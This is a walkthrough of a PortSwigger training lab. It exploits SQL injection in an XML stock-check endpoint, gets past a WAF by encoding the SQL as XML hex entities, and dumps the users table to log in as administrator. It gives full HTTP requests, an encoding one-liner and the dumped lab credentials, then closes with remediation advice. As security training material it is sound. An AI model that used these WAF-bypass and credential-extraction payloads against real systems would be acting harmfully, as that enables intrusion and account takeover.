# Lab: SQL injection with filter bypass via XML encoding
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-in-different-contexts/sql-injection/lab-sql-injection-with-filter-bypass-via-XML-encoding)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (In-band / UNION Attack via XML Encoding)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection

---

## Lab Description
This lab contains a SQL injection vulnerability in its stock check feature. The results from the query are returned in the application's response, so we can use a UNION attack to retrieve data from other tables. A Web Application Firewall (WAF) blocks requests containing obvious SQL injection keywords, requiring payload obfuscation via XML encoding to retrieve the `administrator` credentials from the `users` table and log in.

---

> [!NOTE]
> **Tooling Note:**  
> In this write-up, I use **[opentrap](https://opentrap.github.io/opentrap/)** (or **Burp Suite** with **Hackvertor**) to intercept and modify the `POST /product/stock` XML request. If you are using Opentrap without Hackvertor, you can encode individual characters using XML hex entities (`&#xXX;`) manually or generate the full encoded string with Python:  
> `python3 -c "p=\"1 UNION SELECT username || '~' || password FROM users\"; print(''.join(f'&#x{ord(c):x};' for c in p))"`

---

## 1. Analysis
- **Vulnerable Parameter:** `storeId` (submitted in XML body via `POST /product/stock`)
- **Predicted Backend Query:**
  ```sql
  SELECT stock FROM products WHERE product_id = 1 AND store_id = 1;
  ```
- **Detection & WAF Behavior:**
  - The stock check feature sends `productId` and `storeId` inside an XML payload.
  - Evaluating arithmetic like `1+1` inside `<storeId>` returns the stock count for store `2`, showing that `storeId` is concatenated into a numeric SQL query without parameterization.
  - Sending raw SQL keywords such as `1 UNION SELECT NULL` triggers the WAF, returning an `"Attack detected"` response.
  - Because the WAF inspects the raw HTTP body before the backend XML parser decodes XML character entities, encoding characters as XML hex entities (`&#x53;` for `S`, `&#x55;` for `U`) bypasses the signature filter while still executing the decoded SQL on the database.

---

## 2. Exploitation

### Step 1: Confirming SQL injection in the stock check feature
First, open any product page, click **Check stock**, and send the `POST /product/stock` request to **Repeater**. Test whether arithmetic expressions are evaluated by the database inside `<storeId>`.

- **Request:**
  ```http
  POST /product/stock HTTP/2
  Content-Type: application/xml

  <?xml version="1.0" encoding="UTF-8"?>
  <stockCheck>
      <productId>1</productId>
      <storeId>1+1</storeId>
  </stockCheck>
  ```
- **Result:** The response returns `200 OK` with the stock count for store `2` (33 units) instead of store `1` (655 units), confirming that `storeId` is evaluated directly inside a SQL query.

![Step 1](images/step1.png)

---

### Step 2: Confirming the WAF filter
Next, test a basic plaintext `UNION` probe inside `<storeId>` to see how the WAF reacts.

- **Request:**
  ```http
  POST /product/stock HTTP/2
  Content-Type: application/xml

  <?xml version="1.0" encoding="UTF-8"?>
  <stockCheck>
      <productId>1</productId>
      <storeId>1 UNION SELECT NULL</storeId>
  </stockCheck>
  ```
- **Result:** The request is blocked by the WAF with `"Attack detected"` (HTTP `403`), confirming that raw SQL keywords cannot be sent in plaintext.

![Step 2](images/step2.png)

---

### Step 3: Bypassing the WAF via XML encoding & determining column count
To slip past the WAF, encode characters of the blocked SQL keywords using XML hexadecimal entities (`&#x55;` = `U`, `&#x53;` = `S`). After XML parsing on the server, the database receives the original `UNION SELECT` syntax.

- **Payload (1-column test):** `1 &#x55;NION &#x53;ELECT NULL`
- **Payload (2-column test):** `1 &#x55;NION &#x53;ELECT NULL, NULL`
- **Request:**
  ```http
  POST /product/stock HTTP/2
  Content-Type: application/xml

  <?xml version="1.0" encoding="UTF-8"?>
  <stockCheck>
      <productId>1</productId>
      <storeId>1 &#x55;NION &#x53;ELECT NULL</storeId>
  </stockCheck>
  ```
- **Result:** The WAF allows the request through and the server returns `200 OK` (whereas adding a second column with `NULL, NULL` returns 0 units). This confirms both that XML hex encoding bypasses the filter and that the query returns **1 column**.

![Step 3.1](images/step3_1.png)
![Step 3.2](images/step3_2.png)

---

### Step 4: Confirming string output in the single column
Test whether the single returned column accepts and prints string data by injecting `'a'` (encoding `'` as `&#x27;` if needed).

- **Payload:** `1 &#x55;NION &#x53;ELECT &#x27;a&#x27;`
- **Request:**
  ```http
  POST /product/stock HTTP/2
  Content-Type: application/xml

  <?xml version="1.0" encoding="UTF-8"?>
  <stockCheck>
      <productId>1</productId>
      <storeId>1 &#x55;NION &#x53;ELECT &#x27;a&#x27;</storeId>
  </stockCheck>
  ```
- **Result:** The server returns `200 OK` and reflects `a` in the stock check response, confirming that we can retrieve string data through this column.

![Step 4](images/step4.png)

---

### Step 5: Retrieving credentials from the `users` table (Final Payload)
Because the query only returns 1 column, we concatenate `username` and `password` into a single string using `|| '~' ||` and XML-encode the payload so the WAF does not catch `UNION`, `SELECT`, `FROM`, or `'`.

- **Plaintext SQL Payload:**
  ```sql
  1 UNION SELECT username || '~' || password FROM users
  ```
- **XML-Encoded Request:**
  ```http
  POST /product/stock HTTP/2
  Content-Type: application/xml

  <?xml version="1.0" encoding="UTF-8"?>
  <stockCheck>
      <productId>1</productId>
      <storeId>1 &#x55;NION &#x53;ELECT username || &#x27;~&#x27; || password &#x46;ROM users</storeId>
  </stockCheck>
  ```
  *(If using Hackvertor in Burp Suite, wrap the plaintext SQL payload with `<@hex_entities>...</@hex_entities>` to encode every character automatically).*

- **Result:** The server returns `200 OK` and outputs the stock number followed by the user records from the `users` table:
  - `administrator` : `g7cc9hz9ida4v8ojdrse`
  - `carlos` : `lxhqrk4kby2gbt6uehow`
  - `wiener` : `36ncwsaxef18z9v9vt0a`

![Step 5](images/step5.png)

---

### Step 6: Logging in as the administrator
Navigate to `/login` and submit the `administrator` username along with the password recovered in Step 5.
- **Result:** Successfully authenticated as `administrator`, and the lab banner updates to **Solved**.

![Step 6](images/step6.png)

---

## 3. Impact
- **WAF / Filter Bypass:** Inconsistent parsing order between the WAF and the backend XML parser lets attackers smuggle arbitrary SQL statements inside XML entities.
- **Administrative Account Takeover:** An attacker can dump credentials from the `users` table via a UNION query and log in as `administrator`, gaining full control over the application.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Use parameterized queries for all database lookups, including numeric parameters like `productId` and `storeId` extracted from XML bodies.
- **Normalize Before Filtering:** Inspect input only after XML parsing and entity decoding have completed, rather than relying on raw-body WAF signatures alone.
- **Strict Type Validation:** Enforce strict integer validation on `productId` and `storeId` before passing them to the database layer.
